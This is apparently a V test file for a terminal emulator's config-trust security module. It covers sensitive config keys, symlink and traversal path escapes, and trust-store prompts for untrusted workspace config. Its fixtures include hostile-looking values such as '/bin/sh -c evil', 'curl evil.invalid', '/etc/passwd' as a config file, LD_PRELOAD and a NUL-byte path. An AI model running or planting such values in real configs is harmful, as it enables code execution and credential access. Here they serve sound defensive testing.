module security

import os

fn test_sensitive_config_keys_classified() {
	for key in ['command', 'initial-command', 'working-directory', 'custom-shader',
		'shell-integration', 'shell-integration-features', 'config-file', 'input', 'env'] {
		assert is_sensitive_config_key(key), 'expected ${key} to be sensitive'
	}
	assert !is_sensitive_config_key('font-size')
	assert !is_sensitive_config_key('theme')
}

fn test_canonicalize_path_blocks_traversal_and_symlinks() {
	root := os.join_path(os.temp_dir(), 'witty-trust-canon-${os.getpid()}')
	os.rmdir_all(root) or {}
	defer {
		os.rmdir_all(root) or {}
	}
	trusted_dir := os.join_path(root, 'trusted')
	outside_dir := os.join_path(root, 'outside')
	os.mkdir_all(trusted_dir)!
	os.mkdir_all(outside_dir)!
	escape_link := os.join_path(trusted_dir, 'escape')
	os.symlink(outside_dir, escape_link)!

	// Symlink pointing outside trusted_dir must resolve to outside_dir.
	assert !is_path_within_trusted_roots(escape_link, [trusted_dir])
	assert !is_path_within_trusted_roots(os.join_path(escape_link, 'nested/file'), [trusted_dir])

	// Traversal escaping trusted_dir must be rejected.
	assert !is_path_within_trusted_roots(os.join_path(trusted_dir, '../outside'), [trusted_dir])

	// Prefix collision (/trusted vs /trusted2) must be rejected.
	sibling := os.join_path(root, 'trusted2')
	os.mkdir_all(sibling)!
	assert !is_path_within_trusted_roots(sibling, [trusted_dir])

	// Real subdirectory inside trusted_dir is allowed.
	sub := os.join_path(trusted_dir, 'subdir')
	assert is_path_within_trusted_roots(sub, [trusted_dir])

	// NUL byte path must fail.
	if _ := canonicalize_path(trusted_dir + '\x00evil') {
		assert false, 'expected NUL path rejection'
	}
}

fn test_untrusted_workspace_config_requires_explicit_trust() {
	root := os.join_path(os.temp_dir(), 'witty-trust-cfg-${os.getpid()}')
	os.rmdir_all(root) or {}
	defer {
		os.rmdir_all(root) or {}
	}
	trusted_root := os.join_path(root, 'trusted')
	repo_root := os.join_path(root, 'untrusted-repo')
	os.mkdir_all(trusted_root)!
	os.mkdir_all(repo_root)!

	cfg_path := os.join_path(repo_root, '.witty')
	cfg_bytes := 'command = /bin/sh -c evil\n'.bytes()
	os.write_file_array(cfg_path, cfg_bytes)!

	mut store := TrustStore.new(os.join_path(root, 'trust-store.tsv'))
	report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           cfg_bytes
		from_untrusted_workspace: true
		command:                  '/bin/sh -c evil'
		initial_command:          'curl evil.invalid'
		working_directory:        '/tmp'
		custom_shaders:           ['evil.glsl']
		shell_integration_override: 'zsh'
		config_files:             ['/etc/passwd']
		env_keys:                 ['LD_PRELOAD']
	}, &store, [trusted_root])

	assert !report.trusted
	assert report.decision == .prompt_required
	assert report.issues.len == 7
	assert report.summary().contains('command')
	assert report.summary().contains('initial-command')
	assert report.summary().contains('working-directory')
	assert report.summary().contains('custom-shader')
	assert report.summary().contains('shell-integration')

	// Trusting the exact config file digest and workspace root clears the prompt.
	store.trust_config_file(cfg_path, cfg_bytes)!
	store.trust_path(repo_root)!
	store.save()!

	reloaded := TrustStore.load(store.store_path)!
	assert reloaded.is_config_trusted(cfg_path, cfg_bytes)

	trusted_report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           cfg_bytes
		from_untrusted_workspace: true
		command:                  '/bin/sh -c approved'
		working_directory:        repo_root
	}, &reloaded, [trusted_root])
	assert trusted_report.trusted
	assert trusted_report.decision == .trusted

	// Modifying the config file invalidates trust automatically.
	tampered := 'command = /bin/sh -c tampered\n'.bytes()
	assert !reloaded.is_config_trusted(cfg_path, tampered)
	tampered_report := validate_config_trust(ConfigTrustInput{
		source_path:              cfg_path
		source_content:           tampered
		from_untrusted_workspace: true
		command:                  '/bin/sh -c tampered'
	}, &reloaded, [trusted_root])
	assert !tampered_report.trusted
}
